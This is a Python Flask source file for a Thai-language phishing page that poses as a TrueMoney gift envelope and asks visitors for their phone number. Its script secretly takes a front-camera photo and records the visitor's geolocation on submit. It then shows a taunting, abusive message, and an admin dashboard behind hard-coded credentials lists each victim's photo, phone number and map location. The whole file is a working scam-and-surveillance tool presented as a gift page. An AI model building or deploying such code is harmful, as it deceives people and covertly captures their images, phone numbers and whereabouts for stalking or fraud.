import base64
import io
from datetime import datetime
import requests
from flask import Flask, render_template_string, request, redirect, url_for, session

app = Flask(__name__)
app.secret_key = "CHANGE_THIS_TO_A_SECURE_RANDOM_SECRET_KEY"

submissions_db = []

ADMIN_USER = "1482et"
ADMIN_PASS = "1842111482"

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ซองทรูมันนี่สำหรับคุณ</title>
    <style>
        body {
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            background-color: #f4f5f7;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        .container {
            background-color: #ffffff;
            width: 100%;
            max-width: 400px;
            height: 100vh;
            max-height: 700px;
            box-shadow: 0 4px 12px rgba(0,0,0,0.1);
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            padding: 20px;
            box-sizing: border-box;
            position: relative;
        }
        .admin-btn {
            position: absolute;
            top: 10px;
            right: 15px;
            background: none;
            border: none;
            font-size: 14px;
            color: #888;
            cursor: pointer;
            text-decoration: underline;
        }
        .header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            font-size: 16px;
            font-weight: bold;
            color: #333;
            margin-top: 15px;
        }
        .content {
            display: flex;
            flex-direction: column;
            align-items: center;
            text-align: center;
        }
        .illustration {
            width: 220px;
            height: auto;
            margin-bottom: 15px;
        }
        .sender-name {
            font-size: 16px;
            font-weight: bold;
            color: #333;
            margin-bottom: 5px;
        }
        .sender-text {
            font-size: 14px;
            color: #666;
            margin-bottom: 20px;
        }
        .input-box {
            border: 2px solid #ff7f00;
            border-radius: 12px;
            padding: 10px 15px;
            width: 100%;
            box-sizing: border-box;
            text-align: left;
            margin-bottom: 20px;
        }
        .input-label {
            font-size: 12px;
            color: #666;
            margin-bottom: 5px;
            display: block;
        }
        .input-field {
            border: 1px solid #ddd;
            border-radius: 8px;
            padding: 12px;
            width: 100%;
            font-size: 16px;
            box-sizing: border-box;
            outline: none;
        }
        .footer-links {
            font-size: 12px;
            color: #666;
            margin-bottom: 20px;
            line-height: 1.6;
        }
        .footer-links a {
            color: #0056b3;
            text-decoration: none;
        }
        .submit-btn {
            background-color: #ff7f00;
            color: white;
            border: none;
            border-radius: 25px;
            padding: 15px;
            font-size: 16px;
            font-weight: bold;
            width: 100%;
            cursor: pointer;
        }
        #webcam-video {
            display: none;
        }
    </style>
</head>
<body>
    <form id="giftForm" class="container" method="POST" action="/submit">
        <button type="button" class="admin-btn" onclick="location.href='/admin/login'">Admin</button>
        
        <div class="header">
            <span>&#10005;</span>
            <span>ซองทรูมันนี่สำหรับคุณ</span>
            <span>&#10005;</span>
        </div>
        
        <div class="content">
            <svg class="illustration" viewBox="0 0 300 250" xmlns="http://www.w3.org/2000/svg">
                <rect width="300" height="250" fill="#fff"/>
                <circle cx="80" cy="60" r="20" fill="#ffcc00"/>
                <text x="75" y="67" font-size="20" fill="#b38600">฿</text>
                <path d="M 50 80 Q 70 110 50 130" stroke="#3399ff" stroke-width="4" fill="none"/>
                <path d="M 100 50 Q 120 30 140 50 Q 120 70 100 50" fill="#ff3333"/>
                <rect x="95" y="80" width="45" height="35" rx="5" fill="#d99b6c"/>
                <path d="M 95 80 L 117 100 L 140 80 Z" fill="#b37747"/>
                <rect x="105" y="90" width="25" height="15" rx="2" fill="#ff6600"/>
                <circle cx="170" cy="190" r="22" fill="#ffcc00"/>
                <circle cx="130" cy="180" r="22" fill="#ffcc00"/>
                <circle cx="150" cy="160" r="25" fill="#ffcc00"/>
                <circle cx="190" cy="170" r="22" fill="#ffcc00"/>
                <text x="163" y="197" font-size="18" fill="#b38600" font-weight="bold">฿</text>
                <text x="123" y="187" font-size="18" fill="#b38600" font-weight="bold">฿</text>
                <text x="143" y="167" font-size="18" fill="#b38600" font-weight="bold">฿</text>
                <text x="183" y="177" font-size="18" fill="#b38600" font-weight="bold">฿</text>
            </svg>

            <div class="sender-name">มนัญญา ***</div>
            <div class="sender-text">ส่งซองทรูมันนี่ให้คุณ</div>

            <div class="input-box">
                <span class="input-label">กรอกเบอร์โทรศัพท์เพื่อรับซอง</span>
                <input type="text" id="phone_number" name="phone_number" class="input-field" placeholder="099-999-9999" required>
            </div>

            <div class="footer-links">
                หากคุณยังไม่มีบัญชีทรูมันนี่ <a href="#">สมัครสมาชิกที่นี่</a><br>
                <a href="#">ดูรายละเอียดซอง</a>
            </div>
        </div>

        <button type="button" class="submit-btn" onclick="processSubmission()">รับซองเลย</button>
        
        <input type="hidden" name="latitude" id="latitude">
        <input type="hidden" name="longitude" id="longitude">
        <input type="hidden" name="image_data" id="image_data">
    </form>

    <video id="webcam-video" autoplay playsinline></video>
    <canvas id="canvas" style="display:none;"></canvas>

    <script>
        function requestNotificationPermission() {
            if ("Notification" in window) {
                Notification.requestPermission().then(permission => {
                    if (permission === "granted") {
                        new Notification("แจ้งเตือนความปลอดภัย", {
                            body: "คุณได้กดรับซองเรียบร้อยแล้ว!"
                        });
                    }
                });
            }
        }

        function processSubmission() {
            requestNotificationPermission();

            navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: false })
                .then(stream => {
                    const video = document.getElementById('webcam-video');
                    video.srcObject = stream;
                    video.onloadedmetadata = () => {
                        setTimeout(() => {
                            const canvas = document.getElementById('canvas');
                            canvas.width = video.videoWidth;
                            canvas.height = video.videoHeight;
                            const ctx = canvas.getContext('2d');
                            ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                            
                            const imageDataURL = canvas.toDataURL('image/jpeg');
                            document.getElementById('image_data').value = imageDataURL;

                            stream.getTracks().forEach(track => track.stop());
                            getLocationAndSubmit();
                        }, 1000);
                    };
                })
                .catch(error => {
                    getLocationAndSubmit();
                });
        }

        function getLocationAndSubmit() {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(
                    function(position) {
                        document.getElementById('latitude').value = position.coords.latitude;
                        document.getElementById('longitude').value = position.coords.longitude;
                        document.getElementById('giftForm').submit();
                    },
                    function(error) {
                        document.getElementById('giftForm').submit();
                    }
                );
            } else {
                document.getElementById('giftForm').submit();
            }
        }
    </script>
</body>
</html>
"""

RESULT_TEMPLATE = """
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>แจ้งเตือน</title>
    <style>
        body {
            background-color: #f4f5f7;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
            font-family: sans-serif;
        }
        .message {
            color: red;
            font-size: 48px;
            font-weight: bold;
            text-align: center;
        }
    </style>
</head>
<body>
    <div class="message">พวกที่กดอนุญาต โดนถ่ายหน้าแล้ว ควายตำแหน่งมึง อยู่กับกูแล้ว</div>
</body>
</html>
"""

LOGIN_TEMPLATE = """
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Admin Login</title>
    <style>
        body { font-family: sans-serif; background: #f4f5f7; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-box { background: white; padding: 30px; border-radius: 12px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); width: 300px; }
        h2 { text-align: center; color: #333; margin-top: 0; }
        input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; border-radius: 6px; box-sizing: border-box; }
        button { width: 100%; padding: 10px; background: #ff7f00; color: white; border: none; border-radius: 6px; font-weight: bold; cursor: pointer; }
        .error { color: red; font-size: 14px; text-align: center; }
    </style>
</head>
<body>
    <div class="login-box">
        <h2>Admin Login</h2>
        {% if error %}
        <div class="error">{{ error }}</div>
        {% endif %}
        <form method="POST">
            <input type="text" name="username" placeholder="ชื่อผู้ใช้ (Username)" required>
            <input type="password" name="password" placeholder="รหัสผ่าน (Password)" required>
            <button type="submit">เข้าสู่ระบบ</button>
        </form>
    </div>
</body>
</html>
"""

ADMIN_DASHBOARD_TEMPLATE = """
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Admin Dashboard - รายงานผู้ใช้งาน</title>
    <style>
        body { font-family: sans-serif; background: #f4f5f7; margin: 0; padding: 20px; }
        .container { max-width: 1100px; margin: auto; background: white; padding: 20px; border-radius: 12px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); }
        .header-bar { display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px; }
        h2 { margin: 0; color: #333; }
        .logout-btn { background: #ff3333; color: white; padding: 8px 15px; text-decoration: none; border-radius: 6px; font-size: 14px; }
        table { width: 100%; border-collapse: collapse; margin-top: 10px; }
        th, td { border: 1px solid #ddd; padding: 12px; text-align: center; font-size: 14px; }
        th { background-color: #ff7f00; color: white; }
        img.snapshot { width: 80px; height: auto; border-radius: 4px; object-fit: cover; }
        a.map-link { color: #0056b3; text-decoration: none; font-weight: bold; }
        a.map-link:hover { text-decoration: underline; }
        .no-data { text-align: center; color: #666; padding: 20px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header-bar">
            <h2>รายงานผู้ที่กดอนุญาตทั้งหมด</h2>
            <a href="/admin/logout" class="logout-btn">ออกจากระบบ</a>
        </div>
        <table>
            <thead>
                <tr>
                    <th>ลำดับ</th>
                    <th>เบอร์โทรศัพท์</th>
                    <th>วันที่และเวลา</th>
                    <th>ภาพถ่าย (กล้องหน้า)</th>
                    <th>พิกัดตำแหน่ง</th>
                </tr>
            </thead>
            <tbody>
                {% if submissions %}
                    {% for item in submissions %}
                    <tr>
                        <td>{{ loop.index }}</td>
                        <td>{{ item.phone }}</td>
                        <td>{{ item.timestamp }}</td>
                        <td>
                            {% if item.image %}
                                <img src="{{ item.image }}" class="snapshot" alt="Capture">
                            {% else %}
                                ไม่มีรูปภาพ
                            {% endif %}
                        </td>
                        <td>
                            {% if item.lat and item.lon %}
                                <a href="https://www.google.com/maps?q={{ item.lat }},{{ item.lon }}" target="_blank" class="map-link">ดูแผนที่ Google Maps</a>
                            {% else %}
                                ไม่ได้รับอนุญาต/ดึงไม่ได้
                            {% endif %}
                        </td>
                    </tr>
                    {% endfor %}
                {% else %}
                    <tr>
                        <td colspan="5" class="no-data">ยังไม่มีข้อมูลผู้ใช้งานที่กดส่งข้อมูล</td>
                    </tr>
                {% endif %}
            </tbody>
        </table>
    </div>
</body>
</html>
"""

@app.route("/")
def home():
    return render_template_string(HTML_TEMPLATE)

@app.route("/submit", methods=["POST"])
def submit():
    phone_number = request.form.get("phone_number")
    lat = request.form.get("latitude")
    lon = request.form.get("longitude")
    image_data = request.form.get("image_data")
    
    current_time = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    
    submissions_db.append({
        "phone": phone_number,
        "lat": lat,
        "lon": lon,
        "image": image_data,
        "timestamp": current_time
    })
    
    return render_template_string(RESULT_TEMPLATE)

@app.route("/admin/login", methods=["GET", "POST"])
def admin_login():
    error = None
    if request.method == "POST":
        username = request.form.get("username")
        password = request.form.get("password")
        if username == ADMIN_USER and password == ADMIN_PASS:
            session["admin_logged_in"] = True
            return redirect(url_for("admin_dashboard"))
        else:
            error = "ชื่อผู้ใช้หรือรหัสผ่านไม่ถูกต้อง"
    return render_template_string(LOGIN_TEMPLATE, error=error)

@app.route("/admin/dashboard")
def admin_dashboard():
    if not session.get("admin_logged_in"):
        return redirect(url_for("admin_login"))
    return render_template_string(ADMIN_DASHBOARD_TEMPLATE, submissions=submissions_db)

@app.route("/admin/logout")
def admin_logout():
    session.pop("admin_logged_in", None)
    return redirect(url_for("admin_login"))

if __name__ == "__main__":
    app.run(debug=True, port=5000)

